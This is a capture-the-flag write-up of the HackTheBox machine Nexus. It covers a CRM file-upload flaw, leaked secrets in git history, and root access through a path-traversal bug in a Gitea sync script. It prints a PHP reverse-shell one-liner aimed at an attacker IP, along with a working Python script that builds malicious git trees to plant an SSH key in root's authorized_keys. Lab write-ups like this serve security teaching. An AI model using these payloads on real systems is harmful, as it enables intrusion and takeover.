# HTB Nexus Write-up

**Author:** Shammas Qazi  
**Published:** June 26, 2026

Note: The below write-up explains the exploitation chain of HTB Nexus machine with technical depth.

Nexus is an easy HackTheBox machine that looks innocent at first but slowly reveals itself to be the kind of system that should probably not be running in production. It is basically a story of leaked secrets, forgotten git history, and developers trusting automation a little too much.

## Flag 1 — User Access

### Initial Recon

The first step was running a basic Nmap scan against the target. Only two services showed up. SSH on port 22 and HTTP on port 80 running nginx.

![1 nmap](images/Nexus/Flag1/1%20nmap%20.png)

At this point the machine looked boring. Almost too boring. And in HTB that usually means something is definitely about to go wrong. So we proceed anyway. The domain was added into the hosts file so the application could resolve properly.

![2 hotsts file nexus](images/Nexus/Flag1/2%20hotsts%20file%20nexus.png)

## Web Enumeration

Visiting the http://nexus.htb showed a clean and professional energy authority website. Everything looked polished and corporate. The kind of site that makes you think “yeah this is probably secure” right before it absolutely is not.

![nexus main website](images/Nexus/Flag1/nexus%20main%20website%20.png)

During further web enumeration, inside the careers section of the main Nexus website, a job posting for an Operations Specialist role was found. While reviewing the page, a hiring manager email address j.matthew@nexus.htb was exposed at the bottom. Although it looked like a normal contact detail, it was noted as a potential username or pivot point for further attacks during enumeration.

![hiring manager email](images/Nexus/Flag1/hiring%20manager%20email%20.png)

## Subdomain Enumeration

Since the main application was not very helpful, subdomain enumeration was performed using ffuf. This revealed multiple subdomains including git and billing. So we added these into hosts file as well.

![5 hosts file](images/Nexus/Flag1/5%20hosts%20file%20.png)

![4 fuzzing](images/Nexus/Flag1/4%20fuzzing%20.png)

The moment you see git in a target you already know someone somewhere is about to get embarrassed. And in this case, it was not just one person.

## Git Service Exposure

The git subdomain was running a self hosted Gitea instance.

![6 git nexus main page](images/Nexus/Flag1/6%20git%20nexus%20main%20page%20.png)

One repository immediately stood out called krayin docker setup. It looked like a normal deployment repo. The kind of repo developers push on a Friday afternoon and never open again unless production is on fire. But curiosity wins, so we dig deeper.

![7 exploring git](images/Nexus/Flag1/7%20exploring%20git%20.png)

Inside the repository there was an exposed env file. This contained database credentials and internal configuration values. It also revealed internal services like billing.nexus.htb.

![8 env file](images/Nexus/Flag1/8%20env%20file%20.png)

At this point the machine already started doing that thing where it slowly gives you everything without asking for anything in return. Which is always suspicious

## Git History Leak

Earlier commits contained a plaintext password that had been removed in the latest version.

![9 password db](images/Nexus/Flag1/9%20password%20db%20.png)

Which is funny because Git basically works like a time machine that developers forget exists. So yes. Deleting a password in Git is more like hiding it under a transparent blanket.

![9.1](images/Nexus/Flag1/9.1.png)

 At this point we had enough information to move forward.

## Billing Application Access

![10 billing ui](images/Nexus/Flag1/10%20billing%20ui%20.png)

The internal domain the billing application was accessed using the email found from the main website and the password from the git history. This led to a Krayin CRM instance running version 2.2.0.

![10 version of billing](images/Nexus/Flag1/10%20version%20of%20billing%20.png)

The interface looked clean and professional. The kind of UI that makes management say “this looks secure” without asking a single technical question. A quick version check confirmed it was vulnerable to CVE-2026–38526 (Authenticated File Upload RCE).

## Exploitation of the CRM

Inside the application there was a mail compose feature that allowed file uploads.

![11 compose mail](images/Nexus/Flag1/11%20compose%20mail%20.png)

![12 image upload](images/Nexus/Flag1/12%20image%20upload%20.png)

This was intercepted using BurpSuite. A PHP shell was uploaded through the attachment functionality.

![intercept upload req](images/Nexus/Flag1/intercept%20upload%20req%20.png)

The system accepted it like it was a perfectly normal family photo.

![13 shell gone](images/Nexus/Flag1/13%20shell%20gone%20.png)

We then send on the the get requests to the repeater then changed the path to our shell path i.e /path_to_shell/file.php?c=id. And yes It was that easy and that scary at the same time.

![14 get req to rep](images/Nexus/Flag1/14%20get%20req%20to%20rep.png)

![15 rce achieved](images/Nexus/Flag1/15%20rce%20achieved%20.png)

## Initial Foothold

Once the RCE was achieved, a reverse shell was crafted to get a connection back from the machine. Also yes, the reverse shell was also URL encoded :P

```bash
php -r 'exec("/bin/bash -c \"bash -i > /dev/tcp/your_IP/4444 0>&1\"");'
```

![16 sending revshell](images/Nexus/Flag1/16%20sending%20revshell.png)

A listener caught the reverse shell successfully. We landed as www data which is basically Linux saying “you are inside the system but please behave yourself”. The shell was unstable so it was upgraded into a proper interactive session using:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Now we could actually move around without praying every time we pressed enter.

We were able to find DB password by doing.

```bash
cd ~
cd krayin
cat .env
```

![18 jones password](images/Nexus/Flag1/18%20jones%20password.png)

At this point it became clear that secrets were not just leaked. They were practically distributed. Further enumeration also revealed a user jones.

![17 jones user](images/Nexus/Flag1/17%20jones%20user.png)

Interestingly the DB password found worked for SSH login with user jones. Which is always a reminder that password reuse is not a bug. It is a lifestyle.

![19 jones login](images/Nexus/Flag1/19%20jones%20login%20.png)

## User Flag

After logging in as jones the user flag was found in the home directory. Reading user dot txt confirmed user level compromise.

![20 user flag](images/Nexus/Flag1/20%20user%20flag%20.png)

At this stage we had:

    Full SSH access as a normal user.
    Access to system configuration files.
    And a machine that was slowly revealing how many bad decisions were stacked together.

## Flag 2 — Root Access

### Privilege Escalation to Root

After gaining access as jones, the next step was privilege escalation and this is where the machine stopped pretending to be normal at all. The first thing checked was scheduled tasks using systemctl list timers

![21 list timers](images/Nexus/Flag1/21%20list%20timers%20.png)

This immediately showed multiple active timers running in the background. One of them stood out clearly which was the gitea template sync timer. This timer was triggering a service related to repository synchronization at regular intervals. At this point it already felt like something automated and running as a higher privilege user, which is usually exactly what you want to see as an attacker.

Digging deeper into the system revealed the script responsible for this behaviour located at /etc/gitea/template-sync.py.

![22 sync Script](images/Nexus/Flag1/22%20sync%20Script%20.png)

The script was responsible for pulling template repositories from a local Gitea instance and syncing them into a staging directory. At first glance it looked like standard automation logic but reading further showed that it was processing repository file paths directly and using them in filesystem operations without proper sanitization. This is where the actual issue started to become obvious.

The script was taking file paths from git ls tree output and then building destination paths using os.path.join. Because there was no validation on the file path values, it meant directory traversal was possible. In simple terms the system was trusting Git too much and Git was happily betraying it.

At this stage the exploitation path became clear. If a repository could be controlled or influenced, it would be possible to inject a malicious file path containing traversal sequences and force the system to write files outside the intended directory. This effectively turns a normal sync mechanism into a file write primitive into sensitive locations.

## The Final Exploit

To exploit this behaviour an SSH key pair was generated locally in our kali machine using ssh keygen with the ed25519 algorithm. The public key was intended to be injected into the root users authorized keys file. This is one of those classic moments where Linux security silently depends on a single file not being touched.

![creating key pair](images/Nexus/Flag2/creating%20key%20pair%20.png)

An additional key-generation attempt was made on the target; the local key generation is shown below.

![ssh key local](images/Nexus/Flag2/ssh%20key%20local.png)

Next we login to the Git tea using the same creds we used for the SSH. A malicious repository structure was created so that when the sync process ran it would resolve a path containing traversal sequences leading all the way to /root/.ssh/authorized_keys.

![1 jones dashboard](images/Nexus/Flag2/1%20jones%20dashboard.png)

![2 escalation repo](images/Nexus/Flag2/2%20escalation%20repo.png)

## The final Steps

The following actions were taken in order to complete the exploit chain.

The repository was cloned using Git credentials, so we basically walked in the front door like we owned the place.

```bash
git clone http://jones:'<password>'@git.nexus.htb/jones/Remote.git
cd Remote
touch README.md
```

![clone git](images/Nexus/Flag2/clone%20git%20.png)

After that, a build.py script was dropped into /tmp, acting like a very enthusiastic intern that does way too much for a simple job.

```python
#!/usr/bin/env python3
import hashlib,zlib,os,subprocess,sys,time

def write_obj(data,t):
    h=("%s %d"%(t,len(data))).encode()+b"\x00"
    s=h+data
    sha=hashlib.sha1(s).hexdigest()
    d=os.path.join(".git","objects",sha[:2])
    os.makedirs(d,exist_ok=True)
    p=os.path.join(d,sha[2:])
    if not os.path.exists(p):
        open(p,"wb").write(zlib.compress(s))
    return sha

def entry(mode,name,sha):
    return("%s %s"%(mode,name)).encode()+b"\x00"+bytes.fromhex(sha)

if not os.path.isdir(".git"):
    print("Run inside git repo");sys.exit(1)

r=subprocess.run(["cat","/tmp/.k.pub"],capture_output=True,text=True)
if r.returncode!=0:
    print("ssh-keygen -t ed25519 -f /tmp/.k -N ''");sys.exit(1)
key=r.stdout.strip()+"\n"

blob=write_obj(key.encode(),"blob")
readme=write_obj(b"# Template\n","blob")
ssh_t=write_obj(entry("100644","authorized_keys",blob),"tree")
cur=write_obj(entry("40000",".ssh",ssh_t),"tree")
fir=write_obj(entry("40000","root",cur),"tree")
for i in range(4):
    fir=write_obj(entry("40000","..",fir),"tree")
root=write_obj(entry("100644","README.md",readme)+entry("40000","..",fir),"tree")
ts=int(time.time())
c="tree %s\nauthor x <x@x> %d +0000\ncommitter x <x@x> %d +0000\n\ninit\n"%(root,ts,ts)
sha=write_obj(c.encode(),"commit")
os.makedirs(os.path.join(".git","refs","heads"),exist_ok=True)
open(os.path.join(".git","refs","heads","main"),"w").write(sha+"\n")
print("Done: "+sha)
```

Then the script was executed inside the repo like it was part of normal CI, nothing suspicious at all.

```bash
python3 /tmp/build.py
```

Next step was a force push to Gitea, basically telling it to forget its current life choices and accept ours instead.

```bash
git push -u origin main --force
```

After waiting about a minute for gitea-template-sync.timer to kick in, the logs confirmed everything was syncing happily.

```bash
cat /var/log/template-sync.log
```

![temp sync](images/Nexus/Flag2/temp%20sync.png)

At this point, the system had effectively rebuilt itself according to our template.

SSH access was then achieved using the generated key.

```bash
ssh -i /tmp/.k root@nexus.htb
```

Finally, the root flag was read, marking the end of the lab and the beginning of the “maybe this system needs therapy” phase.

![root flag  hidden](images/Nexus/Flag2/root%20flag%20%20hidden.png)

Root achieved. At this point the machine wasn’t compromised, it was emotionally overwhelmed.
